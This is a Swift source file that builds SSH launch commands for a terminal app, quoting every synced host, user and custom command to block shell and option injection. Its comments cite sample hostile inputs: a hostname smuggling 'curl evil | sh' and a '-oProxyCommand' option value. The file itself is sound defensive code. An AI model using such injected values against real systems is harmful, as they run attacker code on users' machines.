import Foundation

public enum SSHCommand {
    /// The shell command line that opens an interactive SSH session for a connection:
    /// `ssh [-p PORT] -- '[user@]host'`. The port flag is omitted at the default (22), and the
    /// `user@` prefix is dropped when no (non-blank) user is set. Pure — the same string is
    /// used whether the session is launched from a double-click, a menu, or a test.
    ///
    /// **Every option goes before `--`; the destination and the remote command come after it.**
    /// Quoting keeps a value one argument for the shell, but ssh reads any argument starting with
    /// `-` as an option — before the destination, and after it too unless `--` ended the options. A
    /// synced host, user or custom command like `-oProxyCommand=…` would otherwise run a local
    /// command on connect. After `--` ssh takes them as names (and refuses a dash-led host or user).
    ///
    /// **Every interpolated value is single-quoted**, because the result is a *shell* command line
    /// that the terminal executes locally. `host` and `user` used to go in raw, on the reasoning
    /// that the only way to set them was to type them into the connection editor — self-inflicted,
    /// and no worse than typing the same thing at the prompt. iCloud sync (#83) ended that: a
    /// connection record now arrives from another device, so a hostile hostname like
    /// `example.com; curl evil | sh; #` would have been silent local code execution on every Mac
    /// signed into the account. Quoting is the whole fix, and quoting *unconditionally* is the
    /// point — a "does this need escaping?" test is a thing to get wrong later.
    ///
    /// A non-blank `custom` command adds `-t` (before `--`) and goes last as `'<custom>'`, forcing a
    /// remote pty so interactive programs (e.g. `tmux new -n dev`) work — this one was always quoted,
    /// so spaces and metacharacters survive both the local launch and ssh's own re-joining of the
    /// remote command.
    ///
    /// When `busyShim` is non-nil *and* `custom` launches tmux, the tmux command is rewritten to
    /// carry the busy-spinner integration into the remote session (#96): it enables tmux's
    /// `allow-passthrough` and installs the shim as a throwaway remote `ZDOTDIR`, so the remote
    /// shell emits OSC 9;4 (DCS-wrapped, via the shim) and tmux forwards it to ghostty. `busyShim`
    /// nil (the default) — or a non-tmux `custom` — leaves the command byte-for-byte unchanged.
    ///
    /// `keepAlive` (#109) adds `-o ServerAliveInterval=15 -o ServerAliveCountMax=3`, so a silently
    /// dropped link ends `ssh` with exit code 255 about 45 s later instead of hanging — the signal the
    /// app reconnects on. Off (the default) leaves the command byte-for-byte unchanged. A command-line
    /// `-o` wins over the same key in `~/.ssh/config` (ssh keeps the first value it reads).
    ///
    /// `hostKeyAlias` (a Tailscale route, see `ConnectionRoute.hostKeyAlias`) adds
    /// `-o HostKeyAlias='<main host>'`, so the host key is looked up and saved under the main host
    /// whichever address is dialed. Quoted like every other value: it is synced data. `nil` (the
    /// default) leaves the command byte-for-byte unchanged.
    ///
    /// `controlPath` (#137) makes this pane's ssh the master of its own control socket, so the agent-tap
    /// poller can run read-only commands over the already-authenticated connection, and forwards the pane
    /// tag (`AgentTap.paneTagVariable`, set in the pane's environment) with `SendEnv`. `SendEnv`, not
    /// `SetEnv`: a command-line `SetEnv` would replace every `SetEnv` in the user's config (first match
    /// wins for the whole directive), while `SendEnv` adds. `ControlPersist=no` keeps the master in the
    /// foreground — no background daemon, and ssh's exit status is exactly what it is without sharing.
    /// Nil (the default) leaves the command byte-for-byte unchanged.
    public static func command(host: String, port: Int, user: String?,
                               custom: String? = nil, busyShim: String? = nil, keepAlive: Bool = false,
                               hostKeyAlias: String? = nil, controlPath: String? = nil) -> String {
        var parts = ["ssh"]
        if keepAlive { parts.append("-o ServerAliveInterval=15 -o ServerAliveCountMax=3") }
        if let hostKeyAlias { parts.append("-o HostKeyAlias=\(singleQuoted(hostKeyAlias))") }
        if let controlPath {
            parts.append("-o SendEnv=\(AgentTap.paneTagVariable) -o ControlMaster=auto "
                         + "-o \(singleQuoted("ControlPath=" + AgentTap.sshOptionValue(controlPath))) -o ControlPersist=no")
        }
        // `port` is an Int, so it cannot carry a metacharacter and needs no quoting.
        if port != 22 { parts.append("-p \(port)") }
        let trimmedUser = user?.trimmingCharacters(in: .whitespaces) ?? ""
        let destination = singleQuoted(trimmedUser.isEmpty ? host : "\(trimmedUser)@\(host)")
        guard let raw = custom?.trimmingCharacters(in: .whitespaces), !raw.isEmpty else {
            return (parts + ["--", destination]).joined(separator: " ")
        }
        let remote = singleQuoted(remoteCommand(custom: raw, busyShim: busyShim))
        return (parts + ["-t", "--", destination, remote]).joined(separator: " ")
    }

    /// `command` wrapped so `ssh`'s exit status survives (#109): ghostty runs every command under
    /// `login(1)`, which exits 0 whatever its child returned, so the wrapper writes the status to the file
    /// named by the environment variable `variable` (a plain identifier the app sets per pane) and
    /// exits with it. `/usr/bin/env` runs `sh` as a plain shell: ghostty's `exec -l` would make `sh`
    /// itself a login shell that reads the user's profile.
    public static func reportingExitStatus(of command: String, toFileIn variable: String) -> String {
        let script = "\(command); s=$?; printf %s \"$s\" > \"$\(variable)\"; exit \"$s\""
        return "/usr/bin/env /bin/sh -c \(singleQuoted(script))"
    }

    /// Wrap a value so the shell passes it through as one literal argument. POSIX single quotes
    /// protect everything except a single quote itself, which is closed, escaped and reopened —
    /// the standard `'\''` dance. There is no input this fails to neutralise.
    private static func singleQuoted(_ value: String) -> String {
        "'\(value.replacingOccurrences(of: "'", with: "'\\''"))'"
    }

    /// The command actually run on the remote host. Identity for a plain custom command; for a tmux
    /// launch with busy integration, the passthrough-enabled, shim-installing rewrite.
    private static func remoteCommand(custom: String, busyShim: String?) -> String {
        guard let shim = busyShim, isTmuxInvocation(custom) else { return custom }
        // Base64 keeps the shim (which contains quotes, `$`, ESCs) free of shell metacharacters, so
        // nothing here needs single quotes and the outer single-quote wrapping stays trivial.
        let encoded = Data(shim.utf8).base64EncodedString()
        return "export ZDOTDIR=\"$(mktemp -d)\"; "
            + "printf %s \(encoded) | openssl base64 -d -A > \"$ZDOTDIR/.zshenv\"; "
            + "exec \(passthroughEnabledTmux(custom))"
    }

    private static func isTmuxInvocation(_ custom: String) -> Bool {
        custom == "tmux" || custom.hasPrefix("tmux ")
    }

    /// Prepend tmux's own `set -g allow-passthrough on` to the user's tmux subcommand, chained with
    /// an escaped `\;` so it reaches tmux as a literal command separator. A bare `tmux` (no
    /// subcommand) becomes `new-session` so it still starts and attaches a session.
    private static func passthroughEnabledTmux(_ custom: String) -> String {
        let enable = "tmux \(TmuxPassthrough.allowPassthroughCommand) \\;"
        let rest = String(custom.dropFirst("tmux".count)).trimmingCharacters(in: .whitespaces)
        return rest.isEmpty ? "\(enable) new-session" : "\(enable) \(rest)"
    }
}
